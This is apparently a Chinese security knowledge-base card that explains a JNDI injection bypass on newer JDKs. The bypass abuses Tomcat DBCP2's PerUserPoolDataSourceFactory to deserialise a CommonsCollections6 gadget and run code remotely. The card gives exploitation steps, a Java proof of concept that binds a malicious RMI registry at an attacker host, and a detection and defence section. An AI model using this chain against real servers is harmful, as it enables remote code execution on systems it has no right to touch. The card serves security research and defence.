---
id: web-java-deserialization-jndi-tomcat-dbcp2-peruserpooldatasourcefactory-deserialize-rce
title: JNDI 本地工厂 Tomcat DBCP2 PerUserPoolDataSourceFactory：getNewInstance 对 RefAddr 的 byte[] 调 ObjectInputStream，注入 CC6 原生链 RCE
type: scenario
domain: web
path: web/java/deserialization/jndi
technique: jndi-local-factory-tomcat-dbcp2-peruserpool-deserialize
tags:
- java
- jndi
- rmi
- high-version
- local-factory
- tomcat
- dbcp2
- deserialization
- commons-collections
- rce
cve: []
severity: critical
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1142
  verified_at: '2026-12-13T10:00:56+08:00'
  notes: 已对照原文源码与8张调试截图核对；修正调用栈中 getNewInstance 与 deserialize 的类归属；原文实测环境为 JDK 1.8.0_65，高版本可利用性依赖 factoriesFilter 边界，卡内已注明
url: /docs/web/java/deserialization/jndi/web-java-deserialization-jndi-tomcat-dbcp2-peruserpooldatasourcefactory-deserialize-rce/
draft: false
kb_aliases:
- org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSourceFactory
- PerUserPoolDataSourceFactory 反序列化
- perUserDefaultAutoCommit 反序列化
- BinaryRefAddr 反序列化
- JNDI 本地工厂反序列化
- 高版本 JNDI 绕过本地工厂
---

## 一句话结论

JDK 高版本关闭远程 codebase 后，若目标 classpath 带 Tomcat DBCP2，可把 RMI/LDAP 返回的 `Reference` 的 `factoryClassName` 指向本地 `org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSourceFactory`、`className` 设为 `org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSource`；其 `getObjectInstance → getNewInstance` 会对 `perUserDefaultAutoCommit` 等 RefAddr 的 `byte[]` 内容直接 `new ObjectInputStream(...).readObject()`，把原生反序列化链（如 CommonsCollections6）带进目标进程执行命令，无需 H2/JDBC 或远程类加载。

## 原理

- **高版本 JNDI 仍会加载本地工厂**：`NamingManager.getObjectFactoryFromReference` 先用 `factoryClassName` 在本地 classpath 加载工厂类；只有本地找不到且 `factoryClassLocation` 非空时才受 `trustURLCodebase` 限制。把 `factoryClassLocation` 置空、选一个目标已有的工厂类，即可绕过“高版本不能远程加载类”的限制。
- **工厂链**：`PerUserPoolDataSourceFactory extends InstanceKeyDataSourceFactory`。
  - `getObjectInstance(refObj, ...)`：当 `refObj` 是 `Reference` 且 `isCorrectClass(ref.getClassName())` 为真时（`isCorrectClass` 只接受 `PerUserPoolDataSource.class.getName()`，即 `org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSource`），进入 `getNewInstance(ref)`。
  - `getNewInstance(ref)`：依次读取名为 `defaultMaxTotal`、`defaultMaxIdle`、`perUserDefaultAutoCommit`、`perUserDefaultTransactionIsolation`、`perUserMaxTotal`、`perUserMaxIdle`、`perUserMaxWaitMillis`、`perUserDefaultReadOnly` 等 `RefAddr`；其中六个以 `perUser` 开头的属性把内容强转 `byte[]` 后调用 `deserialize(byte[])`。
  - `deserialize(byte[])` 的实现就是 `ObjectInputStream(new ByteArrayInputStream(data)).readObject()`——攻击者传入的字节直接进入原生反序列化。
- **为什么能 RCE**：反序列化发生在工厂方法内部、`lookup()` 的调用栈上；只要目标 classpath 存在可用 gadget（如 commons-collections 的 CC6：`HashMap.readObject → TiedMapEntry.hashCode → LazyMap.get → ChainedTransformer → InvokerTransformer.exec`），`readObject()` 期间就会执行命令。`setPerUserDefaultAutoCommit((Map)...)` 等 setter 只是接收结果，命令在 `deserialize` 返回前已执行。
- **一次 Reference 可放多份 payload**：`Reference.add(RefAddr)` 可添加多个 `BinaryRefAddr`，六个可反序列化属性名各放一份序列化数据，就会执行多次（原文放入 6 份，弹出 6 个计算器）。
- **与 JDBC 型本地工厂的区别**：这条链不依赖 `javax.sql.DataSource` 的数据库建连，也不需要 H2/JDBC 驱动；入口条件只是 Tomcat DBCP2 的类在 classpath 上（Tomcat 应用使用 DBCP2 数据源时常见），加上任意一条原生反序列化 gadget。

## 触发条件

- 存在用户可控的 JNDI `lookup`（RMI 或 LDAP 均可，取决于目标对 Reference 的处理路径）。
- 目标 JDK 已关闭远程 codebase（高版本默认 `trustURLCodebase=false`），但未限制本地工厂类。
- 目标 classpath 含 Tomcat DBCP2（如 `org.apache.tomcat:tomcat-dbcp`），且 `PerUserPoolDataSourceFactory` 可被加载。
- 目标 classpath 含可用的原生反序列化 gadget（CommonsCollections 等），版本满足 gadget 条件。
- 较新 JDK 对工厂类另有 `jdk.jndi.object.factoriesFilter` 等限制、RMI 路径也存在额外过滤，投放前需按目标 JDK 版本核对（相关边界见 [[web-java-deser-jndi-dbcp2-basicdatasource-h2-init]]）。

## 利用步骤

1. 确认 JNDI 注入入口可达，并判断目标 classpath 是否有 Tomcat DBCP2 与 commons-collections。
2. 用 ysoserial 或自写代码生成 gadget 字节（如 CommonsCollections6 的 `HashMap` payload），保存为 `1.bin`。
3. 起恶意 RMI Registry（或 LDAP 服务），绑定一个 `ReferenceWrapper`，Reference 参数为：`className=org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSource`，`factoryClassName=org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSourceFactory`，`factoryClassLocation=null`（空）。
4. 调用 `ref.add(new BinaryRefAddr("perUserDefaultAutoCommit", Files.readAllBytes(...)))` 把序列化字节放进 RefAddr；可对六个 `perUser*` 属性重复添加。
5. 诱导受害者 `InitialContext.lookup("rmi://attacker:8888/deser")`：`getObjectInstance` 校验 className 后经 `getNewInstance → deserialize → readObject` 触发 gadget，命令在目标进程执行。
6. 无回显时用 DNS/HTTP 带外确认执行，或选择可直接回连的 gadget。

## PoC

```java
// 恶意 RMI 服务端（JDK8 环境，依赖 tomcat-dbcp + commons-collections）
Registry registry = LocateRegistry.createRegistry(8888);
ResourceRef ref = new ResourceRef(
    "org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSource", // className，必须精确匹配
    null, "", "",
    true,
    "org.apache.tomcat.dbcp.dbcp2.datasources.PerUserPoolDataSourceFactory", // 本地工厂类
    null);                                                             // factoryClassLocation 必须为空
byte[] payload = Files.readAllBytes(Paths.get("cc6.bin"));             // CC6 序列化字节
ref.add(new BinaryRefAddr("perUserDefaultAutoCommit", payload));
// 其余可反序列化属性名：perUserDefaultTransactionIsolation、perUserMaxTotal、
// perUserMaxIdle、perUserMaxWaitMillis、perUserDefaultReadOnly
registry.bind("deser", new ReferenceWrapper(ref));

// 受害者侧（仅需一次 lookup）
new InitialContext().lookup("rmi://attacker:8888/deser");
```

调用栈关键帧（原文调试所得）：

```text
PerUserPoolDataSourceFactory.getObjectInstance
  -> InstanceKeyDataSourceFactory.getObjectInstance
    -> PerUserPoolDataSourceFactory.getNewInstance
      -> InstanceKeyDataSourceFactory.deserialize
        -> ObjectInputStream.readObject   // gadget 触发点
```

说明：PoC 按原文源码与调试栈整理，未在仓库环境复跑；原文使用 `org.apache.tomcat:tomcat-dbcp:9.0.38` + JDK 1.8.0_65 完成弹计算器验证（图07/08）。

## 变体与关联

- 同属“JNDI 高版本本地工厂”家族的其他落点：commons-dbcp2 `BasicDataSourceFactory` + H2 INIT（[[web-java-deser-jndi-dbcp2-basicdatasource-h2-init]]）、Tomcat JDBC Pool `DataSourceFactory`（[[web-java-deserialization-jndi-tomcat-resourcefactory-jdbc-bypass]]）、c3p0 `JavaBeanObjectFactory`（[[web-java-deserialization-jndi-high-version-c3p0-javabeanobjectfactory]]）、Vibur DBCP（[[web-java-deserialization-jndi-viburdbcp-objectfactory-jdbc]]）。
- Tomcat `BeanFactory` 家族（`forceString` 反射 setter）见 [[web-java-deserialization-jndi-high-version-beanfactory-el]] 与 [[web-java-deserialization-jndi-tomcat-beanfactory-gadget-catalog]]；本卡不是 setter 注入，而是工厂内部直接反序列化。
- LDAP `javaSerializedData` 属性级反序列化见 [[web-java-deserialization-jndi-ldap-javaserializeddata-deser]]；本卡是 Reference 的 RefAddr 工厂路径。
- 低版本 JDK 远程 codebase 路径见 [[web-java-deserialization-jndi-low-version-rmi-ldap-remote-codebase]]。

## 检测与防御

- 如无必要禁用 JNDI 外部 lookup；必须使用时限制协议与主机白名单，禁止指向不可信服务。
- 通过 `jdk.jndi.object.factoriesFilter` 收紧允许的工厂类（只放行业务实际需要的类），并升级 JDK 到已默认限制工厂/序列化数据的版本。
- 移除不必要的 Tomcat DBCP2 依赖；移除或限制 commons-collections 等 gadget 库（`serialVersionUID`/类白名单、`ObjectInputFilter`）。
- 对 RMI/LDAP 响应做检测：`Reference` 中出现 `factoryClassName` 指向 DBCP2/DataSource 工厂、`BinaryRefAddr` 携带二进制内容，均为高风险信号；这些流量可被 IDS 规则捕获。
- 应用侧永远不要在工厂/反序列化逻辑中处理来自网络 Reference 的字节。
